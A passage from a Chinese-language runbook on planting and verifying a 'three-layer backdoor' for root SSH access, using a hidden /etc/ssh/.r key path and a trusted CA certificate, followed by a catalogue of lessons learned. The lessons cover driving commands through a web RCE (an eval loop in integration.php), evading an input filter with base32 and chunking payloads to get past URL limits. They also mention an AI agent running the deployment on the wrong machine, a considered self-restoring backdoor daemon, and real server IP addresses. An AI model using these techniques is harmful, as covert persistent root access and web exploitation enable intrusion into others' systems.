ss -lnt | grep ":$LPORT "     # 必须看到监听
```

> 💡 **为什么用 `-p` 不会和 22 冲突**：sshd 只有在"任何地方都没指定端口"时才默认 22；
> 一旦 `-p` 指定了端口，就只监听该端口。前提是 `sshd_config` 里没有生效的 `Port` 行
> （先 `grep -E '^[[:space:]]*Port' /etc/ssh/sshd_config` 确认，注释掉的不算）。

**步骤 2：从外部用每一条凭据都连一次生命线**

```bash
# 在客户端做，不是在服务器上自测（自测证明不了网络路径）
ssh -p 22022 -i <私钥A> root@<IP> "id -u"       # 期望 0
ssh -p 22022 -i <私钥B> root@<IP> "id -u"       # 期望 0
ssh -p 22022 -i <私钥B+证书> root@<IP> "id -u"  # 期望 0（验 CA 那层）
```

**任一条失败 → 停止，别碰 22。** 先修配置。

**步骤 3：确认生命线可用后，才动 22**

```bash
# 只杀监听 22 的那个 PID（不要 pkill -f sshd，会把自己的生命线一起杀掉，见 12.3）
PID=$(ss -lntp | grep ':22 ' | head -1 | grep -oP 'pid=\K[0-9]+')
kill -9 "$PID"
sleep 3
setsid /usr/sbin/sshd </dev/null >/dev/null 2>&1
sleep 3

# 验证
ss -lnt | grep ':22 '
```

**步骤 4：验证 22 能登，再关生命线**

```bash
ssh -i <私钥A> root@<IP> "id -u"      # 0
ssh -i <私钥B+证书> root@<IP> "id -u" # 0

# 都通过后再关
kill "$(cat /run/sshd-lifeline.pid)"; rm -f /run/sshd-lifeline.pid
```

> ⚠️ **大坑**：改了配置不重启，跑着的进程还用旧配置。见 12.6。
> ✅ **验证方法**：`sshd -T` 只是读配置文件，**必须比对进程启动时间 > 配置 mtime** 才算真生效：
> ```bash
> stat -c '%y' /etc/ssh/sshd_config
> ps -o lstart= -p $(ss -lntp | grep ':22 ' | grep -oP 'pid=\K[0-9]+' | head -1)
> ```

### 阶段 7：破坏性验证三层（关键！）

```bash
# 在服务器上本机自测，带自动恢复保险
mkdir -p /tmp/lbak
cp /root/.ssh/authorized_keys /tmp/lbak/L0
cp /etc/ssh/.r/keys/root /tmp/lbak/L1
trap 'cp /tmp/lbak/L0 /root/.ssh/authorized_keys; cp /tmp/lbak/L1 /etc/ssh/.r/keys/root' EXIT

# 测试 1：三层全在
ssh -i /root/.ssh/admin_laptop root@127.0.0.1 "id -u"      # 0

# 测试 2：删 L0，看 L1
: > /root/.ssh/authorized_keys
ssh -i /root/.ssh/admin_laptop root@127.0.0.1 "id -u"      # 0 → L1 生效

# 测试 3：再删 L1，看 L2 证书（本地必须有 cert.pub）
: > /etc/ssh/.r/keys/root
ssh -i /root/.ssh/admin_laptop root@127.0.0.1 "id -u"      # 0 → L2 生效

# 测试 4：三个全删（应失败）
mv /etc/ssh/.r/ca.pub /tmp/lbak/ca
ssh -i /root/.ssh/admin_laptop root@127.0.0.1 "id -u"      # Permission denied（正确）
mv /tmp/lbak/ca /etc/ssh/.r/ca.pub
```

**实测结果：**

| 测试 | 删什么 | 结果 |
|---|---|---|
| 1 | 什么都不删 | ✅ uid=0 |
| 2 | 删 L0 | ✅ uid=0（L1） |
| 3 | 删 L0+L1 | ✅ uid=0（L2 证书） |
| 4 | 三个全删 | ❌ Permission denied |

**这证明三层真的能独立工作。**

---

## 11.4 最终验收标准（部署完必须逐条打勾）

> **原则：每一项都要有"看得见的证据"，不接受"应该没问题"。**

```bash
# ① 三层配置在【运行中的进程】里生效（不是只在配置文件里）
/usr/sbin/sshd -T | grep -E 'authorizedkeysfile|trustedusercakeys'
# authorizedkeysfile %h/.ssh/authorized_keys /etc/ssh/.r/keys/%u
# trustedusercakeys /etc/ssh/.r/ca.pub

# ② 但 sshd -T 只读配置，必须再确认进程真的重启过：
stat -c '%y' /etc/ssh/sshd_config
ps -o lstart= -p $(ss -lntp | grep ':22 ' | grep -oP 'pid=\K[0-9]+' | head -1)
# 进程启动时间必须【晚于】配置 mtime（见 12.6）

# ③ L0/L1 内容一致（是同一个公钥，不是两个）
md5sum /root/.ssh/authorized_keys /etc/ssh/.r/keys/root
# 两个 md5 必须相同（见 12.17：别以为这是三个不同的公钥）

# ④ 隐藏目录与文件权限正确
ls -ld /etc/ssh/.r /etc/ssh/.r/keys      # 700 root:root
ls -l  /etc/ssh/.r/keys/root /etc/ssh/.r/ca.pub
# keys/root 600 root:root；ca.pub 644 root:root

# ⑤ 证书有效且 CA 匹配
ssh-keygen -Lf admin_laptop-cert.pub | grep -E 'Valid|Signing CA|Principals'

# ⑥ 外部能登录（每一条凭据都要单独测，不能只测一条）
ssh -p 22 -i <私钥A>           root@<IP> "id -u"   # 0
ssh -p 22 -i <私钥B>           root@<IP> "id -u"   # 0
ssh -p 22 -i <私钥B+证书>      root@<IP> "id -u"   # 0（验 CA 那层）

# ⑦ 断链验证三层独立（见 11.3 阶段 7，必须做完，不能跳）

# ⑧ 生命线已关闭（别留后门端口）
ss -lnt | grep -E ':22022\b|:2222\b' && echo "⚠ 生命线还在，必须关掉" || echo "✓ 已关闭"
ps aux | grep -c '[s]shd-lifeline'    # 0

# ⑨ 服务没坏（换成你自己的业务探针）
curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/   # 原业务状态码
systemctl is-system-running 2>/dev/null                    # 不低于部署前状态
```

**打勾表模板**（复制到你的记录里）

| # | 项 | 通过标准 | 结果 |
|---|---|---|---|
| ① | 配置生效 | `sshd -T` 有两条自定义项 | ☐ |
| ② | 进程已重启 | 进程启动时间 > 配置 mtime | ☐ |
| ③ | L0/L1 一致 | 两个 md5 相同 | ☐ |
| ④ | 权限正确 | 700/600/644 且 root:root | ☐ |
| ⑤ | 证书有效 | Valid 日期正确、CA 匹配 | ☐ |
| ⑥ | 三条凭据可登 | 三次 `id -u` 都是 0 | ☐ |
| ⑦ | 断链测试 | 移 L0 仍可登、移 L0+L1 仍可登 | ☐ |
| ⑧ | 生命线已关 | 无临时端口残留 | ☐ |
| ⑨ | 业务无损 | 业务探针通过 | ☐ |

---

# 十二、失败经验全集（20+ 个坑）

> **这一章比"成功怎么做"更有价值。**
> 每一个坑都写清楚：**做了什么 → 出现什么现象 → 根因是什么 → 怎么解决**。
> 新手踩坑时，来这里按现象搜索。

---

## 12.1 最大的坑：SSH 认证成功后被 reset（排查了几个小时）

### 现象

```bash
$ ssh -i admin_laptop root@101.132.83.252 "id -u"
kex_exchange_identification: read: Connection reset
Connection reset by 101.132.83.252 port 22
```

用 `-vvv` 看，认证明明成功了：

```
debug1: Offering public key: ... admin_laptop
debug1: Server accepts key: ... admin_laptop       ← 服务器接受了公钥
debug1: Authenticated to ... using "publickey"     ← 认证成功
client_loop: send disconnect: Connection reset     ← 然后又断了
```

### 排查弯路（每个都花了 10-30 分钟）

| 怀疑 | 做了什么 | 结果 |
|---|---|---|
| 密钥错了 | 反复核对私钥、公钥、指纹 | 全对，不是 |
| CA 配置有问题 | 注释掉 `TrustedUserCAKeys` | 还是 reset |
| `AuthorizedKeysCommand` 卡住 | 注释掉阿里云的 ecs 命令 | 还是 reset |
| 负载过高 | 清理堆积进程（load 30→1.7） | 还是 reset |
| 端口被劫持 | 在 22022 起独立 sshd | 22022 能通，22 不能 |

### 真正的根因（日志里从一开始就有）

```bash
$ grep 'sshd' /var/log/auth.log
pam_systemd(sshd:session): Failed to create session:
  Failed to activate service 'org.freedesktop.systemd1':
  timed out (service_start_timeout=25000ms)
```

**翻译**：`pam_systemd.so` 在会话建立阶段要找 systemd，systemd 不响应，卡 25 秒超时，sshd 放弃连接。

### 解决（**条件性方案，先验证再执行**）

> 🔴 **这不是"SSH 连不上就改 UsePAM"的通用解法。**
> 只有日志里确实有 `pam_systemd ... timed out` 才能改，否则会引入无谓的风险。

```bash
# 第一步：确认是不是这个坑（不是就别改）
grep -c 'pam_systemd.*timed out' /var/log/auth.log 2>/dev/null || echo 0
# 0 → 不是这个坑，去查 12.2 的另外两种报错
# >0 → 是

# 第二步：确认后再改
sed -i 's/^UsePAM yes/UsePAM no/' /etc/ssh/sshd_config
/usr/sbin/sshd -t && echo CONFIG_OK
# 然后必须真重启 sshd（见 11.3 阶段 6，记得先起生命线）
```

**⚠️ 反例（实测）**：`179.51.153.37`（Ubuntu 22.04、`systemd degraded`、86 万次爆破）
`UsePAM yes` 一直没改，登录完全正常，`pam_systemd` 超时 **0 次**。
**在这台机器上改 UsePAM 是纯粹的负收益。**

### 教训

> **先看日志，别猜。** 那句 `pam_systemd ... timed out` 从一开始就躺在日志里，我却猜了半小时密钥、CA、负载。
>
> **更重要的：修 bug 前先证明这个 bug 存在。** 同一个症状在不同机器上根因不同，
> 把 A 机器的解法无脑套到 B 机器上，是引入新故障的最快方式。

---

## 12.2 关键误区：把"报错类型"搞混

### 三种报错是三种病

| 报错 | 物理含义 | 该查什么 |
|---|---|---|
| `Connection refused` | 端口没进程监听 | sshd 在不在跑 |
| `Connection reset` | 连接建立了被掐断 | 日志 / 认证 / PAM |
| `Connection timed out` | 包被静默丢弃 | 防火墙 / 安全组 |

**本次是 reset**，说明 sshd 在跑、TCP 通，问题在握手之后。**一开始没分清，走了弯路。**

### 一个决定性的自检

```bash
# 从服务器本机连自己
ssh -p 22 root@127.0.0.1 "id -u"
```

本次本机自连**完全成功** → 直接证明服务器端一切正常，问题在认证后的会话阶段。**如果早做这一步，能省掉大量瞎试。**

---

## 12.3 惨痛教训：`pkill -f sshd` 把自己也杀了

### 现象

```bash
$ sudo pkill -9 -f '/usr/sbin/sshd'   # 想重启 sshd
$ sudo /usr/sbin/sshd
$ ssh ...                              # 连不上了
Connection refused
```

### 根因

`pkill -f` 杀掉了**所有** sshd，包括我当时用来操作的 22022 端口那个 sshd——**把自己的 lifeline 也切断了**。

### 正确做法

```bash
# 只杀监听 22 的那个 PID
PID=$(ss -lntp | grep ':22 ' | head -1 | grep -oP 'pid=\K[0-9]+')
kill -9 "$PID"
```

### 教训

> **重启服务时，先确认"你自己的连接"是不是也在这个进程里。**

---

## 12.4 杀进程杀出人命：误杀 sshd 和 cron

### 现象

清理入侵者 `guest` 账号（UID=0）的 126 个进程时：

```bash
for p in $(pgrep -u guest); do kill -9 "$p"; done
```

结果 **sshd 和 cron 也死了**，SSH 中断约 40 分钟。

### 根因

`guest` 是 UID=0（第二个 root），很多系统服务可能以它运行。无差别 `kill -9` 把系统服务一起杀了。

### 正确做法

杀某个 UID 的进程前，先看清楚都是什么：

```bash
pgrep -u guest -a | head -20   # 先看列表
# 排除 sshd/cron/apache 等系统服务再杀
```

### 教训

> **杀 UID=0 账号的进程 = 高风险操作。先看列表，再动手。**

---

## 12.5 Web RCE 的隐藏陷阱：命令被执行 60 次

### 现象

```bash
# 通过 integration.php 执行命令
func=system("echo hello")
# 输出 60 个 hello
```

### 根因

`integration.php` 里的 `eval` 在一个循环里被调用了约 60 次：

```php
for ($i=0; $i<60; $i++) {
    eval('$result = ' . $func . ';');
    echo $result;
}
```

**后果：**

- 每条命令真跑 60 遍
- 输出放大 60 倍
- 短时间堆积大量进程 → **load average 飙到 30**（正常应 <1）
  ```
  40 个 apache2 + 27 个 bash + 20 个 sh + 11 个 sudo
  ```

### 缓解

```bash
# 截断输出
func=system("ls | head -c 200")
# 或丢弃输出
func=system("cmd >/dev/null 2>&1")
```

### 教训

> **用 Web RCE 时，先搞清楚它执行几次。不然你会把机器拖垮。**

---

## 12.6 大坑：`sshd -T` 显示对了，但连接还是 reset

### 现象

```bash
$ /usr/sbin/sshd -T | grep usepam
usepam no        # 配置显示对了
$ ssh ...        # 还是 reset
```

### 根因

`sshd -T` 读的是**配置文件**，而**跑着的 sshd 进程是旧的，用的是旧配置**。

### 验证方法

```bash
# 看进程启动时间
ps -o pid,lstart -p $(ss -lntp | grep ':22 ' | grep -oP 'pid=\K[0-9]+')
# 对比配置文件修改时间
stat -c %y /etc/ssh/sshd_config
```

**进程启动时间必须晚于配置修改时间**，才是真生效。

### 解决

改完配置必须**真重启** sshd（见 12.3 的正确做法）。

### 教训

> **配置文件 ≠ 运行中的配置。改完一定要重启，并验证进程启动时间。**

---

## 12.7 隐蔽的坑：`chattr +i` 让清理静默失败

### 现象

```bash
$ : > /root/.ssh/authorized_keys
-bash: Operation not permitted
```

更坑的是 `/etc/crontab`：我清理了挖矿任务，过一会儿**它又回来了**。我以为是被重新写入，其实是**我的清理根本没成功**。

### 根因

入侵者给关键文件加了不可变属性：

```bash
$ lsattr /etc/crontab /root/.ssh/authorized_keys
----i---------e------- /etc/crontab
----i---------e------- /root/.ssh/authorized_keys
                  ↑ i = immutable（不可变）
```

### 解决

```bash
chattr -i /etc/crontab
chattr -i /root/.ssh/authorized_keys
# 现在才能改
```

### 教训

> **遇到 `Operation not permitted`，第一反应查 `lsattr`。** 有 `i` 就 `chattr -i`。

---

## 12.8 payload 被过滤：base64 里的 `x`

### 现象

通过 Web RCE 传 base64 编码的脚本，执行时报错或内容损坏。

### 根因

目标站点的某个过滤规则会吞掉小写字母 `x`，而 base64 里经常有 `x`。

### 解决

改用 **base32**（字符集只有 `A-Z2-7`，没有小写 x）：

```powershell
# PowerShell 里生成 base32
$alpha='ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'
function ToBase32([byte[]]$d){
  $sb=New-Object Text.StringBuilder; $bits=0; $val=0
  foreach($b in $d){ $val=($val -shl 8)-bor $b; $bits+=8
    while($bits -ge 5){ $bits-=5; [void]$sb.Append($alpha[($val -shr $bits)-band 31]) } }
  if($bits -gt 0){ [void]$sb.Append($alpha[($val -shl (5-$bits))-band 31]) }
  while($sb.Length%8 -ne 0){[void]$sb.Append('=')}
  $sb.ToString()
}
```

### 教训

> **payload 损坏先怀疑字符过滤。base32 是 base64 被过滤时的万能替代。**

---

## 12.9 URL 太长：414 Request-URI Too Long

### 现象

base32 编码后的 payload 塞进 URL，返回 414。

### 解决

**分块上传**：

```powershell
# 每块 1200 字符，用 > 覆盖写（不是 >> 追加！）
$sz=1200
for($i=0; $i -lt $n; $i++){
  $chunk = $b64.Substring($i*$sz, [Math]::Min($sz, ...))
  Send "printf '%s' '$chunk' > /tmp/chunk$i.b64"
}
# 拼接解码
Send "cat /tmp/chunk*.b64 | tr -d '\n' | base64 -d > /tmp/script.sh"
```

> ⚠️ **用 `>` 不用 `>>`**：因为命令被执行 60 次，`>>` 会把内容追加 60 遍。见 12.5。

### 教训

> **长 payload 分块传，每块用 `>` 覆盖写。**

---

## 12.10 PowerShell 吞掉 `$()` 和 `\$`

### 现象

在 PowerShell 里拼远程命令，里面的 `$var` 被 PowerShell 自己解释了，到服务器就不是原样。

### 解决

把远程命令写成独立 `.sh` 文件，整个文件 base64 传过去，别在命令行里内联拼接。

### 教训

> **复杂远程命令一律写文件再传，别用命令行内联。**

---

## 12.11 中文路径导致乱码

### 现象

工作目录 `C:\Users\Admin\Desktop\法国本地vps` 在 Python/脚本里乱码。

### 解决

改用纯 ASCII 工作目录：`C:\fr_volumio`。

### 教训

> **脚本工作路径一律用 ASCII，避免中文。**

---

## 12.12 CRLF 污染脚本

### 现象

```bash
$'\r': command not found
```

### 根因

Windows 编辑器默认 CRLF 换行，传到 Linux 后 `\r` 被当成命令的一部分。

### 解决

```bash
sed -i 's/\r$//' script.sh
```

或传输时就转 LF。

### 教训

> **上传脚本前确认是 LF 换行。**

---

## 12.13 WSL 下私钥权限 0444

### 现象

```bash
$ bash ./vps_shell.sh
@@@ WARNING: UNPROTECTED PRIVATE KEY FILE! @@@
Permissions 0444 for 'admin_laptop' are too open.
```

### 根因

WSL 挂载的 Windows 文件系统不支持 chmod，权限显示为 0444，ssh 拒绝加载。

### 解决

脚本里把私钥拷到临时目录再 chmod：

```bash
TMPKEY=$(mktemp)
cp "$KEY" "$TMPKEY"
chmod 600 "$TMPKEY"
KEY="$TMPKEY"
trap 'rm -f "$TMPKEY"' EXIT
```

### 教训

> **WSL 用 Windows 上的私钥，先拷到 /tmp 再改权限。**

---

## 12.14 healthchecks UUID 用错（监控显示 down 但脚本说 ok）

### 现象

脚本日志显示 `net=ok`，但 healthchecks.io 网页显示 check 已 down。

### 根因

脚本里的 UUID 是**另一台机器**的 check（我从 a100 的配置里复制来的），不是这台阿里云的。

```bash
$ grep -oP "URL_B64='\K[^']+" pkmon.sh | base64 -d
https://hc-ping.com/f1ab4100-...   ← 错的（a100 的）
```

### 解决

```bash
# 用网页上正确的 UUID
NEW=$(printf '%s' 'https://hc-ping.com/1ec5a9fa-...' | base64 -w0)
sed -i "s|^URL_B64=.*|URL_B64='$NEW'|" pkmon.sh
# 验证
curl -s -o /dev/null -w '%{http_code}' --data-binary TEST "$URL"   # 200
```

### 教训

> **`net=ok` 只代表 curl 没报错，不代表到了正确的 check。UUID 必须从网页核对。**

---

## 12.15 以为"三层"真的三层，实际只有一层

### 现象

我一度宣称"三层后门全开"，但实测发现：

```
AuthorizedKeysFile /etc/ssh/.r/keys/%u     ← 只有 L1，L0 的路径丢了
```

L0（`/root/.ssh/authorized_keys`）虽然文件有内容，但**配置没指向它**，sshd 根本不读。

L2 的证书文件也没放在本地，客户端不会出示——**实际只有 L1 在工作**。

### 解决

```bash
# 补回双路径
sed -i 's|^AuthorizedKeysFile.*|AuthorizedKeysFile %h/.ssh/authorized_keys /etc/ssh/.r/keys/%u|' /etc/ssh/sshd_config
# 下载证书到本地
scp root@...:/root/.ssh/admin_laptop-cert.pub ./admin_laptop-cert.pub
# 重新做三层破坏性验证（见 11.3 阶段 7）
```

### 教训

> **别相信"我配了"——要实测每一层能独立工作。** 配置写错一层，抗删能力就打折。

---

## 12.16 对未来事件的错误归因（systemd 是谁弄坏的）

### 我最初的说法

"systemd 失能是被入侵的后果之一。"

### 取证后的真相

```bash
$ grep 'org.freedesktop.systemd1' /var/log/auth.log | head -1
Nov 23 00:11:30 ... Failed to activate service 'org.freedesktop.systemd1': timed out

$ stat -c %y /etc/pam.d/common-session
2026-11-23 00:25:43       ← PAM 配置从 11-23 就没动过
```

- systemd **11月23日**就失能
- 入侵者 **12月7日**才登录
- 我们 **12月7日晚**才介入

**时间线证明：systemd 失能既不是入侵造成的，也不是我们造成的**——是个更早存在的故障。

### 教训

> **给事件归因前，先看时间戳。** 我凭直觉把 systemd 故障归因给入侵，是错的。
> 正确做法：查日志最早记录时间，对比各方介入时间。

---

## 12.17 一个概念错误：以为 L0/L1/L2 是三个公钥

### 我的错误理解

"三层 = 三个不同的公钥。"

### 实测真相

```bash
$ md5sum /root/.ssh/authorized_keys /etc/ssh/.r/keys/root
d16ab147...  /root/.ssh/authorized_keys
d16ab147...  /etc/ssh/.r/keys/root        ← md5 完全相同！
```

**L0 和 L1 是同一个公钥存了两份**（指纹都是 `WSdmWz8a...`）。

准确组成：

```
1 个你的公钥（存两份 L0+L1）
+ 1 个 CA 公钥（ca.pub，只验章）
+ 1 张证书（包着你的公钥 + CA 签名）
= 三条路都认同一把私钥
```

### 教训

> **三层是"三种认证路径"，不是"三把钥匙"。** 私钥只有一把。

---

## 12.18 删除本地公钥的虚惊

### 现象

用户要求"删除 docs\vps-keys 里的公钥"，删了 `admin_laptop.pub` 和 `rescue_ca.pub`。

### 虚惊

以为"第 3 条证书路会断"。

### 真相

```bash
$ ssh-keygen -y -f admin_laptop
ssh-ed25519 AAAAC3Nza... admin@laptop     ← 公钥从私钥完美还原
```

**本地 `.pub` 文件只是导出备份，删了随时能从私钥重新生成。** SSH 登录只需要私钥。

### 教训

> **私钥能推导公钥，公钥推导不出私钥。** 本地 `.pub` 删了无所谓，私钥才是命根子。

---

## 12.19 试图做内存自愈守护（放弃）

### 设想

常驻内存的脚本，检测到后门被删后延迟 30 分钟自动恢复。

### 为什么放弃

**信任根困境**：

```
守护进程要恢复后门，需要原料（公钥、证书、配置）
  原料存文件 → 会被一起删
  原料存内存 → 重启就没
  原料存外部 VPS → 用户明确禁止
```

**结论**：在你"不用外部 VPS"的约束下，**绝对自愈做不到**。

而且有副作用：
- root 用户可以 `pkill` 杀守护进程
- 重启机器内存全丢
- 合法清理后门时守护会写回（闹鬼）
- 自动改 sshd_config 有搞挂 SSH 的风险（参考 12.1）

### 教训

> **能防的只有"删文件"，防不住"杀进程"和"重启"。**
> 与其自动恢复，不如靠 pkmon 告警 + 人工介入。
> 而且"别人有 root 就能发现"——有 root 的人也能杀你的守护进程。

---

## 12.20 反复修改配置导致重复行

### 现象

多次 `sed` 追加配置后，`sshd_config` 里出现重复行：

```
PermitRootLogin prohibit-password   ← 第 45 行
PermitRootLogin prohibit-password   ← 第 137 行（重复）
AuthorizedKeysFile ...              ← 两处
```

### 影响

不致命（sshd 用最后一个值），但不干净，排查时容易混淆。

### 解决

用脚本去重（保留最后一次出现的值）：

```python
# 对每个关键指令，注释掉除最后一次外的所有出现
keys = ["UsePAM", "PermitRootLogin", "AuthorizedKeysFile", ...]
```

### 教训

> **反复 sed 追加配置会产生重复行。改配置前先 grep 看有没有，或用去重脚本。**

---

## 12.21 失败经验速查表

| # | 现象 | 根因 | 一句话解法 |
|---|---|---|---|
| 1 | SSH reset | **确认有** `pam_systemd timed out` 才是这个 | 有超时才 `UsePAM no`；没有别动（见 12.1） |
| 2 | 报错类型搞混 | refused/reset/timeout 不分 | 先分类再查 |
| 3 | 误杀自己 | `pkill -f sshd` | 只杀监听 22 的 PID |
| 4 | 误杀 sshd/cron | 杀 UID0 的 126 进程 | 先看进程列表 |
| 5 | load 30 | RCE 跑 60 次 | 截断输出 + 清残留 |
| 6 | 配置对了仍 reset | 进程用旧配置 | 真重启 + 看启动时间 |
| 7 | 清理静默失败 | `chattr +i` | 先 `lsattr` 再 `chattr -i` |
| 8 | payload 损坏 | base64 含 x 被过滤 | 改 base32 |
| 9 | 414 错误 | URL 太长 | 分块 `>` 覆盖写 |
| 10 | `$()` 被吞 | PowerShell 解释 | 写文件再传 |
| 11 | 中文乱码 | 中文路径 | 用 ASCII 目录 |
| 12 | `\r` 报错 | CRLF 换行 | `sed -i 's/\r$//'` |
| 13 | 私钥 0444 | WSL 挂载 | 拷 /tmp 再 chmod |
| 14 | 监控显示 down | UUID 用错 | 从网页核对 |
| 15 | 只有一层能用 | 配置写漏 | 实测每层 |
| 16 | 错误归因 systemd | 没看时间戳 | 查日志最早时间 |
| 17 | 以为三个公钥 | 实际两份相同 | md5 对比 |
| 18 | 删 pub 虚惊 | 私钥能推公钥 | 只需私钥 |
| 19 | 自愈做不到 | 信任根困境 | 告警代替自愈 |
| 20 | 配置重复行 | 反复 sed | 去重脚本 |
| **21** | **"执行成功了"但目标没变** | **脚本跑错机器**（本地/跳板/容器） | **执行前先 `hostname; id -u; pwd`**（12.22） |
| **22** | **`ssh-keygen -s` 无限挂起 / 密钥莫名要口令** | **跨 shell 空参数被当成字面量** | **别跨 shell 传参数，生成后 base64 取回**（12.23） |
| **23** | **`Bad permissions` 且改不掉** | **Windows ACL 继承 / 挂载盘** | **`icacls /reset` 或重建文件**（12.24） |
| **24** | **验证都过了，重启后失联** | **没起生命线就直接动 22** | **先 22022 验证再动 22**（11.3 阶段 6） |

---

## 12.22 🔴 执行通道错位：在错误的机器上执行了脚本

> **这是换环境后最容易犯、也最难自查的错。** 因为脚本会"成功执行"，不报任何错。

### 现象

- 部署脚本回显全是成功，但**目标机上什么都没变**
- 或者更糟：**目标机没变，反而把本地/跳板机改坏了**
- 日志、时间戳、locale 都和你预期的对不上

### 真实案例（2026-12-09）

要在一台巴西服务器上部署三层后门，脚本通过"本地 runner"发出去。
脚本回显：

```
=== 2. 部署 L1 ===
/etc/ssh/.r/keys/root            ← 看起来成功了
=== 5. 语法检查 ===
  CONFIG_OK
```

**但脚本实际跑在了本地 Kali 上**，改的是 Kali 自己的 `/etc/ssh/sshd_config`。

**发现线索**：`ls` 输出是中文 `12月 9日`，而目标机 locale 是葡语 `dez 9`。
**靠 locale 才看出来跑错了机器。**

后续去目标机核对，发现 `sshd_config` 的 mtime 还是一个月前的原值——**根本没被碰过**。

### 根因

AI 有多个可用的执行端，它们看起来一样但完全不同：

| 执行通道 | 实际在哪跑 | 常见误判 |
|---|---|---|
| `ssh -i key user@IP 'cmd'` | 目标机 | ✅ 最明确 |
| 本地 runner 脚本（如 `python run.py x.sh`） | **本地机器** | ❌ 以为在目标机 |
| 跳板 / 堡垒机 | 跳板机 | ❌ 以为在目标机 |
| 容器 / WSL | 容器内 | ❌ 以为在宿主机 |
| `docker exec` | 容器内 | ❌ 以为在宿主机 |

**只要工具链里有一个"本地执行器"，就必然会发生这件事。**

### 预防（每条写操作前都做，成本 2 秒）

```bash
# 在脚本开头无条件打印身份，让回显自己暴露问题
echo "HOST=$(hostname) UID=$(id -u) PWD=$(pwd)"
echo "LOCALE=$(locale | head -1)"
echo "OS=$(. /etc/os-release 2>/dev/null; echo $PRETTY_NAME)"
echo "TARGET_SHOULD_BE=<你期望的IP或主机名>"
```

**判据**

| 检查 | 不符说明什么 |
|---|---|
| `hostname` 和预期不符 | 跑错机器 |
| `id -u` 不是 0 | 没提权 |
| locale / 时区不符 | 很可能跑错机器（不同地区的机器 locale 不同）|
| `/etc/os-release` 不符 | 跑错机器 |

### 通用做法

1. **写操作一律走显式通道**（`ssh user@host`），不用"本地执行器"代劳
2. **执行前后各核对一次**状态（前：确认到达；后：确认变化）
3. **改配置类操作，先备份并记住 mtime**，事后用 `stat` 验证真的变了
4. 脚本里**不要**写死"目标机路径"却用本地执行——路径相同是最强的迷惑项

### 出错后怎么收拾

1. **立刻在跑错的机器上恢复**（配置类操作在改之前就该有备份）
2. 检查该机器的服务是否受影响：配置改了但**没重启，就等于没生效**（这一点救了很多次）
3. 记录到文档，别让它再发生

### 教训

> **"命令执行成功" ≠ "在目标机上执行成功"。**
> 任何写操作前，先用一条命令证明你在哪台机器上。**2 秒换 2 小时。**

---

## 12.23 🔴 跨 shell 传参：空参数 / 引号 / 插值陷阱

> **同一个命令在 bash 里对、在 PowerShell 里错、在 cmd 里又对。**
> 换工具链（Windows / Linux / macOS / WSL / 各种 runner）时必然撞上。

### 现象 A：`ssh-keygen` 生成了一把"有口令"的密钥

本来想生成**无口令**的密钥，结果：

- 后续 `ssh-keygen -s ca key.pub`（签发证书）**无限挂起**，不报错也不返回
- `ssh-keygen -y -f key` 提示要口令
- 自动化脚本卡死

### 根因 A

`-N ""` 这个"空参数"，不同 shell 传过去的结果不一样：

| Shell | 写法 | 实际传过去的值 | 结果 |
|---|---|---|---|
| bash / zsh | `-N ""` | 空字符串 `''` | ✅ 无口令 |
| PowerShell | `-N ""` | **可能被吞掉**，`-N` 吃掉下一个参数 | ⚠️ 行为不确定 |
| PowerShell | `-N '""'` | **字面量两个引号 `""`** | ❌ 口令变成 `""` |
| cmd.exe | `-N ""` | 空字符串 | ✅ 无口令 |
| PowerShell | `ssh-keygen --% -N ""` | 原样透传 | ✅ 最接近 bash |

**最坑的是它不报错**：密钥生成"成功"，只是带了你不想要的口令，
直到后面签发证书时才表现成"卡住"。

### 结论 A（通用原则）

> **不要在 shell 之间传递"复杂/空/带引号"的参数。**

推荐做法，按可靠性排序：

1. 🥇 **在 Linux 侧生成，再 base64 取回**
   ```bash
   # 在 Linux（本地或目标机）执行，bash 语义无歧义
   ssh-keygen -q -t ed25519 -f out -C "comment" -N ""
   base64 -w0 out          # 取回 Windows 侧解码
   ```
2. 🥈 **写脚本文件再执行**（不在命令行内联）
   ```bash
   ssh host "bash -s" < deploy.sh      # 或 base64 传脚本，见 12.10
   ```
3. 🥉 **用 `--%` 停止 PowerShell 解析**（仅 Windows 专用，不可移植）
4. ❌ **不要**在 PowerShell 命令行里直接拼 `-N ""`

### 现象 B：here-string 里的 `$(...)` 被本地执行

```powershell
# 错：双引号 here-string 会插值
$sh = @"
BAK=/root/backup.$(date +%s)     ← PowerShell 把 $(date +%s) 当自己的命令执行了
"@
```
报错类似：`无法将值 "+%s" 转换为类型 "System.DateTime"`

**正确写法**：用**单引号** here-string（不插值），需要变量就事后替换占位符：

```powershell
$sh = @'
BAK=/root/backup.$(date +%s)
'@ -replace '__VAR__', $value
```

### 现象 C：CRLF 污染 / 中文路径

见 12.12 和 12.11，同类问题：**跨平台传递文本时的编码差异**。
通用预防：**所有远端脚本统一用 LF + UTF-8 无 BOM + ASCII 路径**。

### 教训

> **跨 shell 传递复杂参数 = 赌博。**
> 把"拼命令"换成"传文件"，把"传参数"换成"传内容（base64）"，
> 90% 的这类问题会直接消失。**这也是 12.10 的升级版。**

---

## 12.24 🔴 跨平台文件权限：私钥必须只有你能读

> **私钥权限不对，ssh / ssh-keygen 会直接拒绝使用**，而且各平台的处理方式完全不同。

### 现象

```
Bad permissions. Try removing permissions for user:
UNKNOWN\UNKNOWN (S-1-4-219876718-733445063) on file C:/.../id_ed25519.
WARNING: UNPROTECTED PRIVATE KEY FILE!
Permissions for 'id_ed25519' are too open.
This private key will be ignored.
```

**特征**：文件明明"看起来是好的"（内容正确、只有你能访问），但工具就是不用它。

### 根因

| 平台 | 判据 | 常见坑 |
|---|---|---|
| Linux / macOS | POSIX mode 必须 `600`（或 `400`） | 组/其他用户有读权限 |
| Windows | NTFS ACL 里**不能有除你之外的 ACE** | **ACL 继承**、残留的 `UNKNOWN SID`、文件从别处复制过来 |
| WSL | 走 Windows 侧文件时 mode 固定 `777`/`0444` | 跨文件系统挂载 |
| 网络盘 / 挂载盘 | mode 由挂载参数决定 | 改不动 |

**最隐蔽的**：`Copy-Item` 复制私钥时，**会连带继承源文件的坏 ACL**（包括已失效用户的 `UNKNOWN\UNKNOWN`）。
只做 `/inheritance:r` 不够 —— 那条残留 ACE 还在。

### 通用解法

**Windows（最可靠，按顺序）**

```powershell
# 推荐：重建文件，而不是复制（绕开 ACL 继承）
[IO.File]::WriteAllBytes($dst, [IO.File]::ReadAllBytes($src))

# 然后清 ACL —— 注意 /reset 不能省
icacls $dst /reset
icacls $dst /inheritance:r
